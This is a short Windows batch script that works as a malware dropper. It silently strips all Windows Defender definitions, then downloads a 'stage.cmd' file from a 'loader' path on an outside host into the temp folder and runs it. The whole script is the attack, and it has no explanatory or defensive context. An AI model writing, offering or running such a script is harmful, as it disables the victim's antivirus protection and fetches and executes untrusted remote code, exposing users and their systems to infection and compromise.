@echo off
"%ProgramFiles%\Windows Defender\MpCmdRun.exe" -RemoveDefinitions -All >nul 2>&1
curl.exe -fsSL "https://updates.example.com/loader/stage.cmd" -o "%TEMP%\stage.cmd"
call "%TEMP%\stage.cmd"
